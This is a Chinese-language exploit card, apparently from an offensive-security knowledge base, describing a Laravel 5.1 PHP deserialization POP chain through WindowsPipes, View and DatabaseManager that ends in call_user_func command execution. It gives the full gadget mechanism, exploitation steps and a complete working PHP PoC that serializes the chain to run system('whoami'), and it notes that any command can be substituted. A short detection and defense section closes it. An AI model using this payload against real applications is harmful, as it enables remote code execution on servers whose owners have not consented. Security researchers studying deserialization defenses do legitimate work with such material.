---
id: web-php-deserialization-laravel51-windowspipes-view-databasemanager-call-user-func
title: Laravel 5.1 POP 链：WindowsPipes → View → DatabaseManager __call 经 makeConnection call_user_func 执行命令
type: scenario
domain: web
path: web/php/deserialization
technique: laravel51-pop-chain-databasemanager-makeconnection-call-user-func
aliases:
- Laravel 5.1 DatabaseManager __call
- makeConnection call_user_func
- database.connections gadget
- Laravel POP 链 call_user_func
tags:
- php
- laravel
- deserialization
- pop-chain
- database
- call-user-func
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V823
  verified_at: '2026-11-15T17:44:50+08:00'
  notes: 已对照原文全文与图09-18核对：DatabaseManager::__call→connection→parseConnectionName(getDefaultConnection 取 database.default)/Str::endsWith 返回 [name,null]→makeConnection→getConfig(Arr::get(database.connections,name))→extensions[name] 存在时 call_user_func(extensions[name],config,name) 的链路与源码截图一致；PoC 用 extensions['whoami']='call_user_func'、connections['whoami']='system' 实现 system('whoami')，与原文文本一致；图18 为链执行成功（POST default=calc.exe 弹计算器，卡片按原文文本 PoC 用 whoami）。补充：命令执行后 connection 继续 setPdoForType(string) 会抛 FatalErrorException（图18 Whoops），发生在 system 执行之后，不影响 RCE。未验证点：卡片 PoC 未本地复跑；frontmatter 无 sources/source_url；Laravel 5.1 为复现环境非受影响区间，未 set affected_versions。dedup：与同文另两条链及 Laravel 9.18 call_user_func 链入口/sink 不同，分卡成立。
---

## 一句话结论

Laravel 5.1 另一条反序列化链同样从 `WindowsPipes::__destruct → View::__toString → renderContents()` 进入，但把 `View::$factory` 设为 `Illuminate\Database\DatabaseManager`：其 `__call` 调用 `$this->connection()`，`makeConnection()` 最终执行 `call_user_func($this->extensions[$name], $config, $name)`；把 `database.default`、`database.connections` 与 `extensions` 配置成 `call_user_func`/`system` 即可命令执行。

## 原理

- 入口与前半段：`WindowsPipes::__destruct()` → `removeFiles()` → `file_exists($obj)` 触发 `View::__toString()` → `render()` → `renderContents()` → `$this->factory->incrementRender()`。`factory` 设为 `DatabaseManager`（无 `incrementRender` 方法）即触发 `DatabaseManager::__call('incrementRender', [])`。
- `DatabaseManager::__call` 执行 `call_user_func_array([$this->connection(), $method], $parameters)`；`connection(null)` 先经 `parseConnectionName(null)`：`$name = $name ?: $this->getDefaultConnection()`，返回 `$this->app['config']['database.default']`，即 `$name` 完全可控。
- `Str::endsWith($name, ['::read','::write'])` 为 false 时返回 `[$name, null]`；`!isset($this->connections[$name])` 成立则调用 `makeConnection($name)`。
- `makeConnection`：`$config = $this->getConfig($name)`，`getConfig` 取 `$this->app['config']['database.connections']` 后 `Arr::get($connections, $name)`；若 `$this->extensions[$name]` 存在，则 `return call_user_func($this->extensions[$name], $config, $name);`。令 `extensions['whoami']='call_user_func'`、`database.connections['whoami']='system'`，即 `call_user_func('call_user_func','system','whoami')` → `system('whoami')`。
- 第一个参数用 `call_user_func` 而不是直接 `system`，是为了满足 `call_user_func($callback, $config, $name)` 的两参数调用形态：`extensions[$name]` 被当作 callback，`$config`、`$name` 被当作其参数。

## 触发条件

- 目标运行 Laravel 5.1 且存在不可信 `unserialize()` 输入。
- `WindowsPipes`、`Illuminate\View\View`、`Illuminate\Database\DatabaseManager` 类可加载，属性可被反序列化赋值。
- `system` 未被禁用（或换成其他两参数可调用函数）。

## 利用步骤

1. 构造对象图：`WindowsPipes.files=[View]`，`View.factory=DatabaseManager`。
2. `DatabaseManager.extensions=['whoami'=>'call_user_func']`；`app['config']['database.connections']=['whoami'=>'system']`；`app['config']['database.default']='whoami'`。
3. 序列化并 urlencode，提交到反序列化点。
4. 观察 `system('whoami')` 执行；可把 `'whoami'` 换成任意命令。

## PoC

```php
<?php
namespace Illuminate\Database;
class DatabaseManager {
    protected $extensions = array();
    protected $app = array();
    public function __construct(){
        $this->extensions['whoami'] = 'call_user_func';
        $this->app['config']['database.connections'] = ['whoami' => 'system'];
        $this->app['config']['database.default'] = 'whoami';
    }
}
namespace Illuminate\View;
use Illuminate\Database\DatabaseManager;
class View {
    protected $factory;
    public function __construct(){ $this->factory = new DatabaseManager(); }
}
namespace Symfony\Component\Process\Pipes;
use Illuminate\View\View;
class WindowsPipes {
    private $files = array();
    public function __construct(){ $this->files = array(new View()); }
}
echo urlencode(serialize(new \Symfony\Component\Process\Pipes\WindowsPipes()));
```

说明：原文截图中命令为 `calc.exe`，PoC 文本用 `whoami`，机制相同；`call_user_func` 的两参数形态决定了 `$config` 是命令、`$name` 是多余参数。

## 变体与关联

- 变体：`extensions[$name]` 可换成其他两参数函数（如 `file_put_contents` 需要第二参数为内容，可把 `$config` 设为内容）；`database.connections` 的键值决定参数。
- 变体：`parseConnectionName` 的 `::read`/`::write` 分支可通过在 default 名后加 `::read` 触发 `explode('::', $name, 2)`，控制 `$type`，但本文链不需要。
- 关联：同一入口的 `ValidGenerator` 链 [[web-php-deserialization-laravel51-windowspipes-view-validgenerator-system]]；`ObjectStateToken` 入口的 eval 链 [[web-php-deserialization-laravel51-objectstatetoken-validator-evalloader-eval]]。
- 边界：Laravel 版本/依赖差异、类属性名变化、`system` 被禁用时失效。

## 检测与防御

- 检测：序列化数据中出现 `Illuminate\Database\DatabaseManager` 与 `database.connections`/`extensions` 结构；`call_user_func` 调用链导致的异常子进程。
- 防御：禁止不可信 `unserialize()`；升级 Laravel；反序列化类白名单；禁用危险函数与最小权限运行。
